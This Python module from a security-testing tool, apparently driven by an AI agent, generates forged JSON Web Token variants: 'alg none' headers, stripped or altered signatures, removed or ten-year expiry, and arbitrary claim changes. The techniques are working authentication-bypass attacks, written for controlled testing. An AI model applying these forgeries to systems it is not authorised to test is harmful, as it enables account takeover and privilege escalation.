"""Fixed JSON Web Token variants AIRT applies to a token it holds (a token jar), and facts about such a token.

The model never sees the token: `send_request(session="token:<name>", token_variant={...})` builds the variant
host-side and sends it. Every variant is a named, fixed change; nothing here guesses or brute-forces a key, holds
a key, or touches the network."""
from __future__ import annotations

import base64
import binascii
import json
import re
import time
from datetime import datetime, timezone

from .common import OpError

# variant id -> (family id of the jwt playbook, what it does)
VARIANTS: dict[str, tuple[str, str]] = {
    "signature_changed": ("claim_swap", "The same token with its last signature character replaced: the control, "
                                        "which a server that checks the signature refuses."),
    "signature_removed": ("claim_swap", "Header and payload unchanged, third segment empty."),
    "alg_none": ("alg_none", "Header alg set to the none algorithm (case: lower, capital, upper), other header "
                             "members kept, third segment empty."),
    "expiry_removed": ("expiry_claims", "Payload without exp, original signature kept."),
    "expiry_extended": ("expiry_claims", "Payload exp set to ten years from now, original signature kept."),
    "claim_set": ("claim_swap", "Payload with one claim set to a value you give, original signature kept."),
    "claim_set_unsigned": ("alg_none", "The same claim change with the none algorithm and an empty third segment."),
}
NONE_CASES = {"lower": "none", "capital": "None", "upper": "NONE"}
SPEC_KEYS = {"variant", "case", "claim", "value"}
CLAIM_NAME = re.compile(r"[A-Za-z0-9_.:-]{1,60}")
SEGMENT = re.compile(r"[A-Za-z0-9_-]*")
MAX_VALUE_CHARS = 200
TEN_YEARS = 10 * 365 * 24 * 3600
TIMES = ("exp", "nbf", "iat")


def _decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def _encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode("ascii").rstrip("=")


def _encode_json(obj: dict) -> str:
    return _encode(json.dumps(obj, separators=(",", ":")).encode("utf-8"))


def _parse(token) -> tuple[str, dict, str, dict, str]:
    """(header segment, header, payload segment, payload, signature segment); not_a_jwt when it is not a JWT."""
    parts = str(token).strip().split(".")
    if len(parts) != 3 or not all(SEGMENT.fullmatch(p) for p in parts) or not parts[0] or not parts[1]:
        raise OpError("the token is not a JSON Web Token (three base64url segments)", "not_a_jwt")
    try:
        header, payload = json.loads(_decode(parts[0])), json.loads(_decode(parts[1]))
        _decode(parts[2])
    except (ValueError, binascii.Error):
        raise OpError("the token is not a JSON Web Token (header and payload are not JSON)", "not_a_jwt")
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise OpError("the token is not a JSON Web Token (header and payload are not objects)", "not_a_jwt")
    return parts[0], header, parts[1], payload, parts[2]


def _kind(value) -> str:
    if isinstance(value, bool):
        return "boolean"
    if isinstance(value, (int, float)):
        return "number"
    return {str: "string", dict: "object", list: "array", type(None): "null"}.get(type(value), "string")


def _iso(value) -> str | None:
    if isinstance(value, bool) or not isinstance(value, (int, float)):
        return None
    try:
        return datetime.fromtimestamp(value, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    except (OverflowError, OSError, ValueError):
        return None


def facts(token: str) -> dict:
    """What a tester needs to know about a token without its values: algorithm, claim names and types, the three
    time claims, and whether it has expired. Never a claim value other than those times, never the signature."""
    try:
        _, header, _, payload, sig = _parse(token)
    except OpError:
        return {"jwt": False, "length": len(str(token))}
    times = {k: _iso(payload[k]) for k in TIMES if k in payload}
    times = {k: v for k, v in times.items() if v is not None}
    exp = payload.get("exp")
    expired = (exp < time.time()) if isinstance(exp, (int, float)) and not isinstance(exp, bool) else None
    alg = header.get("alg")
    return {"jwt": True, "alg": None if alg is None else str(alg)[:40],
            "header_members": sorted(str(k)[:80] for k in header)[:100],
            "claims": [{"name": str(k)[:80], "type": _kind(payload[k])} for k in sorted(payload, key=str)][:200],
            "times": times, "expired": expired, "signature_bytes": len(_decode(sig))}


def check_spec(spec) -> dict:
    """Validate a variant spec ({variant, optional case, claim, value}); returns a normalized copy."""
    if not isinstance(spec, dict):
        raise OpError("token_variant must be an object", "bad_input")
    extra = set(spec) - SPEC_KEYS
    if extra:
        raise OpError(f"token_variant has unknown keys {sorted(extra)}", "bad_input")
    variant = spec.get("variant")
    if not isinstance(variant, str) or variant not in VARIANTS:
        raise OpError(f"token_variant.variant is one of {sorted(VARIANTS)}", "bad_input")
    out: dict = {"variant": variant}
    if variant in ("alg_none", "claim_set_unsigned"):
        case = spec.get("case", "lower")
        if case not in NONE_CASES:
            raise OpError(f"token_variant.case is one of {sorted(NONE_CASES)}", "bad_input")
        out["case"] = case
    elif "case" in spec:
        raise OpError(f"token_variant.case applies only to alg_none and claim_set_unsigned, not {variant}", "bad_input")
    if variant in ("claim_set", "claim_set_unsigned"):
        claim = spec.get("claim")
        if not isinstance(claim, str) or not CLAIM_NAME.fullmatch(claim):
            raise OpError("token_variant.claim is required: a claim name of letters, digits and _ . : - (60 at most)",
                          "bad_input")
        if "value" not in spec:
            raise OpError("token_variant.value is required with claim_set (a JSON scalar or a list of scalars)",
                          "bad_input")
        value = spec["value"]
        scalar = (str, int, float, bool, type(None))
        if not (isinstance(value, scalar) or (isinstance(value, list) and all(isinstance(v, scalar) for v in value))):
            raise OpError("token_variant.value must be a JSON scalar or a list of scalars", "bad_input")
        try:
            size = len(json.dumps(value, allow_nan=False))
        except ValueError:
            raise OpError("token_variant.value must be a finite JSON value", "bad_input")
        if size > MAX_VALUE_CHARS:
            raise OpError(f"token_variant.value is longer than {MAX_VALUE_CHARS} characters", "bad_input")
        out.update({"claim": claim, "value": value})
    elif "claim" in spec or "value" in spec:
        raise OpError(f"token_variant.claim and value apply only to claim_set variants, not {variant}", "bad_input")
    return out


def apply(token: str, spec: dict) -> str:
    """The variant of `token` that `spec` names. Raises OpError bad_input or not_a_jwt."""
    spec = check_spec(spec)
    variant = spec["variant"]
    h_seg, header, p_seg, payload, sig = _parse(token)
    none_header = {**header, "alg": NONE_CASES[spec.get("case", "lower")]}
    if variant == "signature_changed":
        if not sig:
            raise OpError("the token has no signature to change", "bad_input")
        alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
        flipped = alphabet[alphabet.index(sig[-1]) ^ 32]      # flips the top bit of the last sextet: the bytes change
        return f"{h_seg}.{p_seg}.{sig[:-1]}{flipped}"
    if variant == "signature_removed":
        return f"{h_seg}.{p_seg}."
    if variant == "alg_none":
        return f"{_encode_json(none_header)}.{p_seg}."
    if variant == "expiry_removed":
        return f"{h_seg}.{_encode_json({k: v for k, v in payload.items() if k != 'exp'})}.{sig}"
    if variant == "expiry_extended":
        return f"{h_seg}.{_encode_json({**payload, 'exp': int(time.time()) + TEN_YEARS})}.{sig}"
    changed = _encode_json({**payload, spec["claim"]: spec["value"]})
    if variant == "claim_set":
        return f"{h_seg}.{changed}.{sig}"
    return f"{_encode_json(none_header)}.{changed}."          # claim_set_unsigned
